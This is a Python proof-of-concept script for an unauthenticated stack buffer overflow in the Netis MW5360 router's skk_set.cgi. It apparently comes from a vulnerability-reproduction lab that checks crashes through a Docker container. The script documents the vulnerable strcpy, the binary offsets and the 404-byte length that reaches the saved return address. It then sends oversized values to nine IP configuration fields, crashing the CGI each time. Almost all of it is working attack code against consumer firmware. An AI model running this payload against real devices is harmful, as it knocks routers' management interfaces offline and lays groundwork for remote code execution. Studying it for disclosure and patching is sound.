#!/usr/bin/env python3
"""VULN-mw5360-59-stkof-settbl-type6-ipfields — Netis Systems MW5360 V1.0.1.7563
unauthenticated stack-buffer overflow via the skk_set.cgi type-6 (IP) MIB fields
(values longer than the 0x100-byte stack buffer in loop_setTbl).  CWE-121/CWE-787.

Reachability (netis.cgi.mips, MIPS32-LE, base 0x400000, symbols from .dynsym):

  POST /cgi-bin/skk_set.cgi  (form: mode_name=skk_set&time_set=1&wl_link=0&<field>=<raw>)
    -> skk_set 0x419790 -> loop_set 0x4193b4 (CGI_SET_FUNC_MAP 0x43b2a0; `time_set`
       record: f1 0x4148f4 returns 0)
    -> setTblList 0x41653c -> loop_setTbl 0x41552c (a2 = mib_table 0x43d5d8,
       a3 = *(u32*)0x43b8e0 pMib)

loop_setTbl 0x41552c (frame 0x1d8):
  0x415550..0x415564  memset($fp+0x40, 0, 0x100)   <-- 0x100-byte stack buffer
  descriptor (0x44 bytes): name@+4, type@+0x2c, offset@+0x30, size@+0x38,
                           stride@+0x3a, sub@+0x3c
  type 6 (IP) dispatches via jump table 0x427ac8[6] -> 0x415f58:

    00415f8c  addiu $t8, $fp, 0x40
    00415f90  move  $a0, $t8
    00415f94  lw    $a1, 0x34($fp)      ; raw form value (NOT base64)
    00415f98  jal   strcpy              ; PLT 0x429a50 — NO length argument
    00415fa0..0x415fd0  pMib+offset -> a1 ; inet_aton($fp+0x40, pMib+offset)

So any type-6 field accepts an arbitrary-length raw string that is strcpy'd into
the 0x100-byte frame buffer.  Decoded... raw length >= 404 writes through
$fp+0x194 -> the saved $ra at $fp+0x1d4 (same frame layout as the type-16
Base64decode branch of VULN-mw5360-41).

`lanIpAddr` (the first type-6 field, offset 0x1) is already covered by
CVE-2026-152159 (via lan_ip_set=mod).  The MIB descriptor table (libapmib.so,
0x44-byte records) has 10 type-6 fields; this entry covers the remaining 9:

    lanSubMask 0x5 | lanDefGw 0x9 | dhcpClientStart 0xe | dhcpClientEnd 0x12
    dns1 0x126 | dns2 0x12a | dmzHost 0x12f | lanDns1 0xac97 | lanDns2 0xac9b

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0;
  3. control: lanSubMask="255.255.255.0" -> ["SUCCESS"], no segv;
  4. control: lanSubMask='A'*256 (NUL at $fp+0x100) -> ["SUCCESS"], no segv;
  5. control: lanSubMask='A'*396 (140 past the 0x100 buffer, stops before saved
     $s0) -> ["SUCCESS"], no segv;
  6. for each of the 9 type-6 fields (after clearing the post-crash LOCK by
     re-posting time_set=1 until ["SUCCESS"]): <field>='A'*404 does not return
     ["SUCCESS"] (CGI dies mid-request), boa.log segv_handler count grows by 1
     and the log gains "./skk_set.cgi(segv_handler+0x40)[0x4071d0]";
  7. after the last crash, the next skk_set.cgi request returns ["LOCK"];
  8. boa itself is still alive: GET /login.html -> 200.

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper).

Usage:
    python3 poc/vuln-mw5360-59-stkof-settbl-type6-ipfields.py --target http://127.0.0.1:PORT
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-59-stkof-settbl-type6-ipfields.py --target 127.0.0.1 --port PORT
"""
import argparse
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

FIELD_SPECS = [
    ("lanSubMask", 0x5),
    ("lanDefGw", 0x9),
    ("dhcpClientStart", 0xe),
    ("dhcpClientEnd", 0x12),
    ("dns1", 0x126),
    ("dns2", 0x12a),
    ("dmzHost", 0x12f),
    ("lanDns1", 0xac97),
    ("lanDns2", 0xac9b),
]
SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
BUF_FILL = 256
PAD_END = 396
TRIGGER_LEN = 404


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def segv_count(container):
    return boa_log(container).count("segv_handler")


def post_form(base, params, timeout=15):
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


def field_post(base, field, value, timeout=15):
    params = {"mode_name": "skk_set", "time_set": "1", "wl_link": "0"}
    if field is not None:
        params[field] = value
    return post_form(base, params, timeout=timeout)


def unlock(base, tries=12):
    """After a crash the CGI leaves a global lock; post a bare time_set until
    ["SUCCESS"] comes back (lab-observed: a few LOCK answers then SUCCESS)."""
    last = ""
    for i in range(tries):
        st, body = field_post(base, None, None)
        last = f"HTTP {st} body={body[:60]!r}"
        if st == 200 and '"SUCCESS"' in body:
            return True, i, last
        if not (st == 200 and '"LOCK"' in body):
            return False, i, last
    return False, tries, last


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def json_field(body, key):
    m = re.search(r'"' + re.escape(key) + r'"\s*:\s*"([^"]*)"', body)
    return m.group(1) if m else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline
    n0 = segv_count(container)
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0, f"segv_count={n0}")

    # --- 2. unauthenticated context
    st, body = http_request(f"{base}{STATE_QUERY}")
    lf = json_field(body, "login_flag") or "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3-5. controls on the first type-6 field (lanSubMask)
    st, body = field_post(base, "lanSubMask", "255.255.255.0")
    checks.add("control: lanSubMask='255.255.255.0' -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")

    st, body = field_post(base, "lanSubMask", "A" * BUF_FILL)
    checks.add("control: lanSubMask='A'*256 (NUL at $fp+0x100) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")

    st, body = field_post(base, "lanSubMask", "A" * PAD_END)
    checks.add("control: lanSubMask='A'*396 (140 bytes past the 0x100 buffer, "
               "stops before saved $s0) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")

    n1 = segv_count(container)
    checks.add("control: the 3 controls add no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 6. trigger every type-6 field with 404 raw bytes
    n_before = n1
    for field, off in FIELD_SPECS:
        st, body = field_post(base, field, "A" * TRIGGER_LEN)
        log = boa_log(container)
        n_after = log.count("segv_handler")
        ok = (not (st == 200 and '"SUCCESS"' in body)) and n_after == n_before + 1 \
            and SEGV_MARK in log
        tail = " | ".join(log.strip().splitlines()[-1:])
        checks.add(f"trigger[{field}] (offset 0x{off:x}): {field}='A'*404 -> no "
                   f"[\"SUCCESS\"] + segv_handler count {n_before}->{n_after}",
                   ok, f"HTTP {st} body={body[:60]!r} tail={tail[:160]}")
        n_before = n_after
        if field != FIELD_SPECS[-1][0]:
            ok_u, tries, last = unlock(base)
            checks.add(f"unlock after {field} (re-post time_set=1 until [\"SUCCESS\"])",
                       ok_u, f"tries={tries} {last}")

    # --- 7. post-crash LOCK on the next skk_set request
    st, body = field_post(base, "lanSubMask", "255.255.255.0")
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body, f"HTTP {st} body={body[:80]!r}")

    # --- 8. boa still alive
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi time_set=1 <field>='A'*404 "
          "overflowed loop_setTbl's 0x100 stack buffer ($fp+0x40) in the type-6 IP "
          "strcpy branch (0x415f8c, strcpy PLT 0x429a50): all 9 remaining type-6 "
          "MIB fields crashed the CGI (lanSubMask 0x5, lanDefGw 0x9, "
          "dhcpClientStart 0xe, dhcpClientEnd 0x12, dns1 0x126, dns2 0x12a, "
          "dmzHost 0x12f, lanDns1 0xac97, lanDns2 0xac9b; each -> HTTP 200 empty "
          "body + boa.log segv_handler line), controls lanSubMask 255.255.255.0 / "
          "'A'*256 / 'A'*396 -> [\"SUCCESS\"] no segv, post-crash next request -> "
          "[\"LOCK\"]; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
